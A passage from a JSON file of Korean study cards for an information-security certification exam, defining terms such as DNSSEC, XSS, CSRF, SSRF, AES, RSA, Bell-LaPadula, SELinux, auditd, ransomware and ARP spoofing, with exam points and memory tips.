        "<strong>함정·암기:</strong> WPA2-PSK는 4-way handshake 캡처로 오프라인 크래킹이 가능하지만 SAE는 매 접속마다 상호 인증이 필요하다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] DNSSEC (DNS 보안 확장 프로토콜)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> DNS 응답 데이터에 공개키 기반 전자서명(RRSIG)을 부착하여 악의적인 DNS 캐시 포이즈닝 및 도메인 파밍을 방지하는 보안 표준.",
        "<strong>출제 포인트:</strong> RRSIG·DNSKEY·DS·NSEC 레코드로 응답의 출처 인증과 무결성을 보장하는 확장으로, 기밀성은 제공하지 않는다.",
        "<strong>함정·암기:</strong> DNSSEC는 '서명 검증'이지 '암호화'가 아니다. DNS over HTTPS와 구분해야 한다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] PreparedStatement (파라미터화된 쿼리 (바인딩 변수))",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> SQL 쿼리 컴파일 시점에 입력값을 데이터 리터럴로 고정 바인딩하여, 사용자 입력값이 쿼리 문법 구조를 변조하지 못하도록 만드는 SQLi 최우선 방어책.",
        "<strong>출제 포인트:</strong> SQLi 근본 대책으로, SQL 구조를 미리 컴파일하고 값만 바인딩해 코드와 데이터를 분리하는 원리가 출제된다.",
        "<strong>함정·암기:</strong> 입력 검증·이스케이프는 보조 수단이다. '바인딩 변수'가 정답 키워드다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] Stored XSS (저장형 크로스사이트 스크립팅)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 공격자가 삽입한 악성 자바스크립트가 게시판 DB에 영구 저장되어, 해당 글을 조회하는 모든 무고한 사용자의 브라우저에서 자동 실행되는 가장 치명적인 XSS.",
        "<strong>출제 포인트:</strong> 게시판·프로필에 악성 스크립트가 저장되어 다수 사용자에게 실행되는 유형으로, 출력 인코딩과 CSP가 대응책이다.",
        "<strong>함정·암기:</strong> 반사형(Reflected)·DOM 기반과 구분한다. 저장형은 '지속성'이 특징이다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] CSRF Token (크로스사이트 요청 위조 방지 토큰)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 사용자의 세션마다 서버가 예측 불가능한 난수 토큰을 발급하여 폼 전송 시 검증함으로써, 타 사이트로부터 위조된 비인가 상태 변경 요청을 차단하는 기법.",
        "<strong>출제 포인트:</strong> 추측 불가능한 토큰을 세션에 묶어 요청마다 검증하는 CSRF 방어 기법으로, SameSite 쿠키와 병행한다.",
        "<strong>함정·암기:</strong> CSRF는 '인증된 사용자의 브라우저'를 이용한다. 토큰·Referer 검증·SameSite가 3대 대책이다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] SSRF (Server-Side Request Forgery)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 웹 서버가 취약한 URL 요청 파라미터를 그대로 처리할 때, 공격자가 서버를 중계 삼아 접근 통제된 내부망 인트라넷이나 클라우드 메타데이터 API를 호출하는 공격.",
        "<strong>출제 포인트:</strong> 서버가 사용자 입력 URL로 요청을 보내 내부망·클라우드 메타데이터(169.254.169.254)에 접근하는 취약점. 화이트리스트·아웃바운드 차단이 대응이다.",
        "<strong>함정·암기:</strong> XXE와 결과가 비슷하지만 원인이 다르다. SSRF는 'URL 요청 기능' 자체를 악용한다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] HttpOnly (쿠키 보안 플래그)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 브라우저 자바스크립트의 document.cookie 객체 접근을 원천 차단하여, XSS 공격이 발생하더라도 세션 하이재킹용 쿠키 탈취를 방지하는 설정.",
        "<strong>출제 포인트:</strong> document.cookie 접근을 차단해 XSS로 인한 세션 쿠키 탈취를 막는 플래그로, Secure·SameSite와 함께 출제된다.",
        "<strong>함정·암기:</strong> XSS 실행 자체를 막지 못한다. '쿠키 탈취만 차단'이라는 범위를 정확히 기억한다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] SameSite Cookie (쿠키 전송 범위 제어 속성)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> Strict(타 사이트 링크 시 쿠키 전송 완전 차단) 또는 Lax(안전한 GET 탐색만 허용)를 설정하여 서드파티 컨텍스트에서의 CSRF 공격을 방어하는 최신 표준.",
        "<strong>출제 포인트:</strong> Strict·Lax·None 3값으로 서드파티 컨텍스트의 쿠키 전송을 제어해 CSRF를 완화한다.",
        "<strong>함정·암기:</strong> None 사용 시 Secure가 필수다. Strict는 외부 링크 진입 시 로그인이 풀리는 부작용이 있다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] HSTS (HTTP Strict Transport Security)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 브라우저가 해당 도메인 접속 시 첫 연결부터 모든 통신을 오직 HTTPS로만 강제 연결하도록 지시하여 평문 다운그레이드(SSL Stripping)를 방어하는 헤더.",
        "<strong>출제 포인트:</strong> 첫 접속부터 HTTPS를 강제해 SSL Stripping·다운그레이드를 막는 헤더, max-age·includeSubDomains·preload 옵션이 출제된다.",
        "<strong>함정·암기:</strong> 최초 평문 요청은 여전히 노출되므로 preload 목록 등록이 필요하다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] CSP (Content Security Policy)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 웹 브라우저가 스크립트, 스타일, 이미지 등을 로드하고 실행할 수 있는 신뢰할 수 있는 출처 도메인을 화이트리스트로 지정하여 XSS 및 인젝션을 차단하는 헤더.",
        "<strong>출제 포인트:</strong> script-src·default-src·frame-ancestors 등으로 로드 출처를 화이트리스트화해 XSS·클릭재킹을 완화하는 헤더다.",
        "<strong>함정·암기:</strong> unsafe-inline 허용 시 XSS 방어 효과가 크게 떨어진다. '정책 위반 보고'는 report-uri로 수집한다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] TDE (Transparent Data Encryption)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> DBMS 스토리지 파일 레벨에서 자동으로 실시간 암·복호화를 수행하여, 응용프로그램 수정 없이 백업 파일 유출 시 데이터 평문 유출을 방지하는 투명 암호화.",
        "<strong>출제 포인트:</strong> DB 파일 수준에서 자동 암·복호화해 애플리케이션 수정 없이 백업 유출을 막는 방식으로, API·Plug-in 방식과 비교 출제된다.",
        "<strong>함정·암기:</strong> TDE는 '저장 데이터'만 보호하고 전송 구간·컬럼 단위 암호화는 별도다. 키 관리가 핵심 취약점이다."
      ]
    },
    {
      "type": "term",
      "category": "app",
      "category_name": "애플리케이션 필수 용어",
      "title": "[용어] Dual Signature (이중 서명 (SET 프로토콜))",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 전자상거래에서 주문정보 해시와 결제정보 해시를 결합하여 한 번에 전자서명함으로써, 상점은 카드번호를 못 보고 카드사는 주문 품목을 알 수 없게 보장하는 기법.",
        "<strong>출제 포인트:</strong> SET에서 OI·PI 해시를 결합해 한 번만 서명함으로써 상점은 카드정보를, 카드사는 주문내역을 볼 수 없게 하는 기법이다.",
        "<strong>함정·암기:</strong> 목적이 '프라이버시 보호 + 부인방지'라는 점을 기억한다. 현재는 토큰화·3-D Secure가 대체한다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] Feistel vs SPN (블록 암호 구조)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> Feistel은 평문을 좌우 분할하여 스왑하며 암·복호화 구조가 동일(DES, SEED), SPN은 치환(S-Box)과 순열(P-Box)을 반복해 병렬 연산에 최적화(AES, ARIA).",
        "<strong>출제 포인트:</strong> Feistel(DES·SEED, 좌우 분할·라운드 함수, 암복호 구조 동일)과 SPN(AES·ARIA, S-Box 치환·확산, 병렬성 우수)의 구조 비교가 출제된다.",
        "<strong>함정·암기:</strong> Feistel은 복호화에 별도 역함수가 필요 없다는 장점이 있다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] AES (Advanced Encryption Standard)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> Rijndael 알고리즘 기반 전 세계 표준 대칭키 블록 암호. 128비트 블록 크기, 128/192/256비트 키 길이를 지원하며 고속 하드웨어 연산 지원.",
        "<strong>출제 포인트:</strong> 128bit 블록, 128/192/256bit 키, 10/12/14라운드, SubBytes·ShiftRows·MixColumns·AddRoundKey 4단계가 출제된다.",
        "<strong>함정·암기:</strong> AES는 '블록 암호'이며 운용모드(CBC·GCM)가 함께 지정되어야 실제 암호화가 완성된다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] CTR Mode (카운터 운영 모드)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 1씩 증가하는 카운터 값을 블록 암호화한 뒤 평문과 XOR 연산하는 운영 모드로, 완벽한 병렬 처리가 가능하여 최신 고속 보안 통신에서 널리 활용.",
        "<strong>출제 포인트:</strong> 카운터를 암호화해 키스트림을 만들고 XOR하는 모드로, 병렬 처리·랜덤 액세스가 가능하지만 nonce 재사용 시 치명적이다.",
        "<strong>함정·암기:</strong> 같은 키·같은 nonce로 두 번 암호화하면 두 평문의 XOR이 노출된다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] RSA (소인수분해 기반 공개키 암호)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 거대한 두 소수의 곱을 구하기는 쉬우나 합성수를 소인수분해하기는 극도로 어렵다는 수학적 난해성을 활용한 공개키 암호 및 전자서명 알고리즘.",
        "<strong>출제 포인트:</strong> 소인수분해 기반, 키 길이 2048bit 이상 권고, 암호화·전자서명 모두 사용 가능하나 처리 속도가 느려 하이브리드로 운용한다.",
        "<strong>함정·암기:</strong> RSA는 대칭키 암호화보다 1000배 이상 느리다. 그래서 전자봉투(하이브리드)를 쓴다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] ECC (타원곡선 암호 (Elliptic Curve))",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 타원곡선 상의 이산대수 난해성에 기반하여, 256비트의 매우 짧은 키 길이로 RSA 3,072비트와 동등한 안전성을 제공하는 모바일/경량 표준 공개키 암호.",
        "<strong>출제 포인트:</strong> 타원곡선 이산대수 기반으로 256bit가 RSA 3072bit와 동등한 안전성을 제공해 모바일·IoT·인증서에 적합하다.",
        "<strong>함정·암기:</strong> 키 길이 대비 안전성이 높다는 점이 장점이며, 양자컴퓨터에는 RSA와 함께 취약하다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] Collision Resistance (충돌 저항성)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 단방향 해시 함수에서 H(x) = H(y)를 만족하는 임의의 서로 다른 두 입력값 쌍 (x, y)를 찾아내는 것이 계산상 불가능해야 한다는 안전성 특성.",
        "<strong>출제 포인트:</strong> 역상 저항성·제2역상 저항성·충돌 저항성 3대 특성의 정의를 구분하는 문제가 출제된다.",
        "<strong>함정·암기:</strong> 충돌 저항성은 '서로 다른 두 입력'에서 같은 해시가 나오는 것을 찾기 어려워야 한다는 성질이다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] OCSP (Online Certificate Status Protocol)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 인증서 폐지 목록(CRL) 파일 전체를 다운로드하지 않고, 단일 인증서의 시리얼 번호로 폐지 여부(Good/Revoked/Unknown)를 실시간 온라인 조회하는 프로토콜.",
        "<strong>출제 포인트:</strong> 인증서 시리얼로 폐지 여부를 실시간 조회하는 프로토콜로, CRL(목록 전체 다운로드)과 비교 출제된다.",
        "<strong>함정·암기:</strong> OCSP 응답은 서명 검증이 필요하며, 응답 지연·프라이버시 문제로 Stapling이 쓰인다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] Digital Envelope (전자봉투)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 대용량 본문은 빠른 대칭 세션키로 암호화하고, 그 세션키만을 수신자의 공개키로 암호화하여 함께 전달하는 안전하고 효율적인 하이브리드 암호 전달 기법.",
        "<strong>출제 포인트:</strong> 대칭키로 본문을 암호화하고 세션키를 수신자 공개키로 암호화하는 하이브리드 구조가 출제된다.",
        "<strong>함정·암기:</strong> 기밀성은 확보하지만 송신자 인증·부인방지는 별도 전자서명이 필요하다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] PBKDF2 / bcrypt (패스워드 전용 해시 함수)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 단방향 해시 시 솔트(Salt)를 추가하고 수만 번의 반복 연산(Key Stretching)을 강제하여 GPU 및 전용 하드웨어를 통한 고속 레인보우 테이블 무차별 대입을 무력화함.",
        "<strong>출제 포인트:</strong> salt + 반복 연산(Key Stretching)으로 무차별 대입 비용을 높이는 패스워드 저장 기법, bcrypt·scrypt·Argon2 비교가 출제된다.",
        "<strong>함정·암기:</strong> SHA-256 단독 해시는 속도가 빨라 크래킹에 유리하다. 전용 함수를 써야 한다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] BLP Model (Bell-LaPadula (기밀성 모델))",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> No Read Up(상위 등급 읽기 금지), No Write Down(하위 등급 쓰기 금지) 원칙을 통해 상위 기밀 데이터의 하위 등급 유출을 철저히 차단하는 군사 보안 모델.",
        "<strong>출제 포인트:</strong> No Read Up·No Write Down(★속성)으로 기밀성을 보장하는 모델, Biba와의 대칭 관계가 출제된다.",
        "<strong>함정·암기:</strong> BLP=기밀성, Biba=무결성. 읽기·쓰기 방향을 반대로 외우면 둘 다 틀린다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] Biba Model (비바 무결성 모델)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> No Read Down(하위 무결성 읽기 금지), No Write Up(상위 무결성 쓰기 금지) 원칙을 적용하여 신뢰할 수 없는 오염된 데이터가 상위 시스템으로 유입되는 것을 방지.",
        "<strong>출제 포인트:</strong> No Read Down·No Write Up으로 무결성을 보장하는 모델로, †속성이라고도 한다.",
        "<strong>함정·암기:</strong> Biba는 '오염된 하위 데이터가 상위로 유입되는 것'을 막는다."
      ]
    },
    {
      "type": "term",
      "category": "crypto",
      "category_name": "암호학 필수 용어",
      "title": "[용어] Chinese Wall (만리장성 모델 (이해관계 상충 방지))",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 금융 및 컨설팅 기업에서 사용자의 이전 데이터 접근 이력에 따라 이해관계가 상충되는 경쟁사의 기밀 데이터 접근을 동적으로 차단하는 상업 보안 모델.",
        "<strong>출제 포인트:</strong> 이해관계 충돌 방지를 위해 이전 접근 이력에 따라 동적으로 접근을 차단하는 상업적 보안 모델이다.",
        "<strong>함정·암기:</strong> 금융·컨설팅의 '경쟁사 정보 분리'가 대표 사례다. 정적 규칙이 아니라 이력 기반이다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "관리·법률 필수 용어",
      "title": "[용어] ALE / SLE / ARO (정량적 위험분석 3대 공식)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> SLE(단일손실예상액) = 자산가치 × 노출계수, ALE(연간손실예상액) = SLE × ARO(연간발생빈도). 통제 대책 도입 타당성은 통제 전후 ALE 절감액으로 평가.",
        "<strong>출제 포인트:</strong> SLE=자산가치×노출계수, ALE=SLE×ARO 공식 계산 문제가 출제된다. 대책 도입 판단은 ALE 절감액과 비용 비교다.",
        "<strong>함정·암기:</strong> ALE는 '연간' 기준이다. ARO는 횟수(빈도), 노출계수(EF)는 손실 비율(%)이다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "관리·법률 필수 용어",
      "title": "[용어] RTO vs RPO (재해복구 목표 지표)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> RTO(목표 복구 시간)는 재해 발생 후 업무가 정상 복구될 때까지 허용 가능한 최대 다운타임, RPO(목표 복구 시점)는 허용 가능한 최대 데이터 유실 시점.",
        "<strong>출제 포인트:</strong> RTO는 허용 다운타임, RPO는 허용 데이터 유실 시점, MTD는 최대 허용 중단 시간으로 구분하는 문제가 출제된다.",
        "<strong>함정·암기:</strong> RTO는 '시간', RPO는 '시점(데이터)'이다. 숫자가 작을수록 비용이 급증한다."
      ]
    },
    {
      "type": "term",
      "category": "law",
      "category_name": "관리·법률 필수 용어",
      "title": "[용어] 72시간 통지 의무 (개인정보 유출 신고 시한)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 개인정보 유출 사고 확인 시 정당한 사유가 없는 한 72시간 이내에 정보주체에게 통지하고, 1천 명 이상 유출 시 개인정보위 또는 KISA에 법적 필수 신고.",
        "<strong>출제 포인트:</strong> 개인정보 유출 인지 후 72시간 이내 정보주체 통지, 1천 명 이상 유출 시 보호위·KISA 신고 의무가 출제된다.",
        "<strong>함정·암기:</strong> 기산점은 '유출 인지 시점'이다. 통지와 신고의 대상·기한을 구분해 외운다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] chroot (루트 디렉터리 변경 (감옥))",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 프로세스가 인식하는 루트 디렉터리를 특정 경로로 변경하여 그 상위 디렉터리로의 접근을 차단하는 리눅스 격리 기법. FTP·DNS 등 서비스의 홈을 /var/ftp로 묶어 탈출 피해를 줄인다.",
        "<strong>출제:</strong> chroot와 컨테이너(namespace)의 차이를 묻는다. chroot는 파일시스템 경로만 가두고 프로세스·네트워크·사용자 격리는 하지 않는다.",
        "<strong>함정·암기:</strong> chroot 내부에서 root 권한을 얻으면 chroot()를 다시 호출해 탈출할 수 있으므로 완전한 보안 경계가 아니다. 권한 분리(비root 실행)가 병행되어야 한다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] inetd / xinetd (슈퍼 데몬)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 여러 네트워크 서비스(telnet·ftp·pop3 등)를 상시 구동하지 않고 요청이 올 때만 해당 데몬을 대신 실행해 주는 슈퍼 서버. 설정은 /etc/inetd.conf, 확장판 xinetd는 /etc/xinetd.d/ 서비스별 파일을 사용한다.",
        "<strong>출제:</strong> standalone 방식(데몬이 직접 대기, 응답 빠름·자원 상시 점유)과 슈퍼 데몬 방식(자원 절약·응답 지연)의 장단점 비교가 단골.",
        "<strong>함정·암기:</strong> 불필요 서비스(echo·daytime·chargen)가 살아 있으면 증폭·DoS 경로가 된다. xinetd의 disable=yes, TCP Wrapper 연동을 함께 본다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] TCP Wrapper (tcpd) (호스트 접근 제어)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> /etc/hosts.allow와 /etc/hosts.deny로 서비스별 접속 허용·차단 호스트를 지정하는 접근통제 도구. sshd: 192.168.1.0/255.255.255.0 처럼 서비스:호스트 형식으로 기술한다.",
        "<strong>출제:</strong> 두 파일에 동시에 매칭되면 allow가 우선한다는 점, ALL·LOCAL·EXCEPT 키워드 사용법, spawn으로 접속 로그를 남기는 설정이 출제된다.",
        "<strong>함정·암기:</strong> 커널 수준 방화벽이 아니므로 우회 가능성이 있고, xinetd에 tcpd가 내장된 경우 별도 실행이 필요 없다. 순서는 allow → deny."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] SELinux (보안 강화 리눅스)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 미국 NSA가 개발해 커널에 내장한 강제접근통제(MAC) 구현. 모든 주체·객체에 보안 컨텍스트(사용자:역할:타입:등급)를 부여하고 정책 위반을 커널이 차단한다. 모드는 enforcing/permissive/disabled 3종.",
        "<strong>출제:</strong> DAC(소유자 권한)와 MAC(정책)의 차이, getenforce·setenforce·/etc/selinux/config, ls -Z·chcon·restorecon, AVC denied 로그가 한 세트로 나온다.",
        "<strong>함정·암기:</strong> root도 정책 위반 시 차단되며, 파일을 옮긴 뒤 웹 403 오류가 나면 대부분 컨텍스트 불일치다. permissive는 '차단하지 않고 기록만' 한다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] auditd / auditctl (리눅스 감사)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 커널 감사 서브시스템으로, 파일 접근·시스템 콜·권한 변경을 정책에 따라 기록하는 데몬. auditctl -w /etc/passwd -p wa -k passwd_changes 처럼 감시 규칙을 등록하고 감사 로그는 /var/log/audit/audit.log에 남는다.",
        "<strong>출제:</strong> -w(감시 경로), -p(권한 r/w/x/a), -k(검색 키), -a always,exit -S(시스템 콜) 옵션과 ausearch·aureport 조회 명령이 함께 출제된다.",
        "<strong>함정·암기:</strong> 감사 규칙은 재부팅 시 사라지므로 /etc/audit/rules.d/에 영구 등록해야 하고, 로그 변조 방지를 위해 원격 전송과 무결성 보호를 병행한다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] syslog / rsyslog (시스템 로그 전달)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 커널·데몬의 로그를 facility(로그 종류: kern·user·auth·authpriv·cron·daemon·local0~7)와 priority(emerg 0 ~ debug 7) 조합으로 분류해 파일·원격 서버로 전달하는 표준 로깅 체계.",
        "<strong>출제:</strong> /etc/rsyslog.conf의 authpriv.* /var/log/secure 규칙 형식, 원격 전송 시 @(UDP 514)·@@(TCP 514) 구분, priority가 낮은 숫자가 더 심각하다는 점.",
        "<strong>함정·암기:</strong> UDP는 유실·변조에 취약해 중요 로그는 TCP/TLS(rsyslog RELP)로 전송하고, 로그 서버를 별도 분리해야 공격자가 흔적을 지울 수 없다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] LKM 루트킷 (커널 모듈 악성코드)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> Loadable Kernel Module은 커널 기능을 동적으로 확장하는 기법으로, 악성 루트킷이 이 구조를 이용해 시스템 콜 테이블을 후킹하여 프로세스·파일·포트·모듈 목록을 은닉한다.",
        "<strong>출제:</strong> lsmod·/proc/modules 확인, insmod·modprobe·rmmod 명령, 커널 모듈 서명 검증, 사용자 영역 루트킷과의 차이가 출제된다.",
        "<strong>함정·암기:</strong> ps로 보이지 않는 프로세스도 /proc을 직접 대조하면 드러나며, 커널 감염 시에는 신뢰할 수 있는 부팅 매체로 재부팅해 검사해야 한다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] 랜섬웨어 (Ransomware)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 파일·디스크를 암호화하고 복호화 대가를 요구하는 악성코드. 최근에는 탈취 데이터 공개를 함께 협박하는 이중 갈취와 서비스형(RaaS) 생태계가 표준이다. 대표 사례는 SMB 취약점으로 자체 전파한 워너크라이(2017).",
        "<strong>출제:</strong> 감염 경로(RDP 무차별 대입·피싱 첨부·취약점), 대응 절차(격리→증거보존→백업 확인→복구→신고), 3-2-1 백업 원칙이 출제된다.",
        "<strong>함정·암기:</strong> 결제·복호화 도구 신뢰는 금지이며, 백업이 있어도 복구 모의훈련을 하지 않으면 실제 복구에 실패한다. 감염 후 재부팅은 메모리 증거를 소멸시킨다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] Windows SAM / NTLM (계정 데이터베이스·해시)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> SAM(Security Account Manager)은 로컬 계정과 암호 해시를 저장하는 하이브(%SystemRoot%\\System32\\config\\SAM)로, 부팅 시 syskey(BootKey)로 암호화된다. NTLM은 도전-응답 방식 인증 프로토콜이며 NTLM 해시는 salt가 없어 빠르게 크래킹된다.",
        "<strong>출제:</strong> SAM·SYSTEM 파일을 함께 덤프해야 복호화가 가능하다는 점, Pass-the-Hash(NTLM 해시 재사용 인증), mimikatz 도구, 이벤트 4624(성공)·4625(실패)가 출제된다.",
        "<strong>함정·암기:</strong> LM 해시는 대소문자 구분이 없어 14자에서 분할 저장되고 즉시 크래킹된다. NTLMv1 차단·Kerberos 우선 정책이 대책이다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] 계정 잠금 정책 (Account Lockout)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 일정 횟수 인증 실패 시 계정을 일정 시간 사용할 수 없게 만드는 정책. 임계값(Threshold), 잠금 기간(Duration), 카운터 재설정 시간(Reset) 3요소로 구성된다.",
        "<strong>출제:</strong> KISA 권고치는 임계값 5회 이하·잠금 기간 30분 이상·재설정 30분 이상이며, 윈도우는 secpol.msc, 리눅스는 pam_faillock deny=5 unlock_time=1200으로 설정한다.",
        "<strong>함정·암기:</strong> 임계값을 1~2회로 낮추면 타인이 고의로 계정을 잠그는 계정 잠금 DoS에 노출된다. 무차별 대입 방어와 가용성의 균형점이 5회다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] BitLocker / EFS (윈도우 암호화)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> BitLocker는 볼륨 전체를 암호화하는 전디스크 암호화(AES-XTS, TPM 1.2/2.0과 PIN·복구키 연동, 부팅 무결성 측정). EFS는 NTFS 파일 단위 암호화로 사용자 인증서·개인키 기반이며 사용자 프로필에 키가 묶인다.",
        "<strong>출제:</strong> BitLocker(볼륨·부팅 전 인증·TPM)와 EFS(파일 단위·사용자 키)의 적용 범위 차이, 복구키 보관, BitLocker To Go(이동식)가 출제된다.",
        "<strong>함정·암기:</strong> EFS는 파일을 다른 계정·다른 서버로 복사하면 복호화가 불가능해지고, BitLocker도 부팅 중에는 복호화된 상태이므로 실행 중 메모리 공격은 막지 못한다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] 안전한 문자열 함수 (CWE-120 대응)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> 경계 검사를 하지 않는 위험 함수를 길이를 지정하는 안전 함수로 교체하는 시큐어코딩 원칙. strcpy→strlcpy/strncpy, strcat→strlcat/strncat, gets→fgets, sprintf→snprintf, scanf→sscanf(길이 지정)로 대체한다.",
        "<strong>출제:</strong> 버퍼 오버플로우(CWE-120) 취약 코드와 수정 코드를 짝지어 고르는 문제, NULL 종료 보장 필요성, 컴파일러 _FORTIFY_SOURCE·Stack Canary 병행이 출제된다.",
        "<strong>함정·암기:</strong> strncpy는 NULL 종료를 보장하지 않아 buf[len-1]=0 처리가 필요하고, 길이 계산 오류(off-by-one)는 여전히 남는다. strlcpy는 BSD 계열에 한정된다."
      ]
    },
    {
      "type": "term",
      "category": "system",
      "category_name": "시스템 필수 용어",
      "title": "[용어] 마운트 옵션 (noexec·nosuid·nodev)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> /etc/fstab의 파티션 옵션으로 파일시스템별 권한·실행 정책을 강제하는 설정. nosuid(SetUID 무시), noexec(실행 금지), nodev(장치 파일 무시), ro(읽기 전용)를 조합한다.",
        "<strong>출제:</strong> /tmp·/var/tmp·/home에 nosuid·noexec를 적용하는 이유(공용 디렉터리를 통한 권한 상승·악성 실행 차단), KISA U-58·U-59 항목과 연결된다.",
        "<strong>함정·암기:</strong> noexec를 걸어도 스크립트는 셸이 읽어 실행할 수 있어 완전 차단이 아니며, 운영 중인 응용프로그램이 /tmp에 실행 파일을 두면 장애가 발생할 수 있다."
      ]
    },
    {
      "type": "term",
      "category": "network",
      "category_name": "네트워크 필수 용어",
      "title": "[용어] ARP 스푸핑 (ARP Spoofing / Poisoning)",
      "badge": "필수 용어사전",
      "points": [
        "<strong>핵심 정의:</strong> ARP 응답을 위조해 피해자의 ARP 캐시에 공격자 MAC을 게이트웨이 IP로 등록시키는 공격. 이후 모든 트래픽을 공격자를 경유시켜 도청·변조(MITM)한다.",
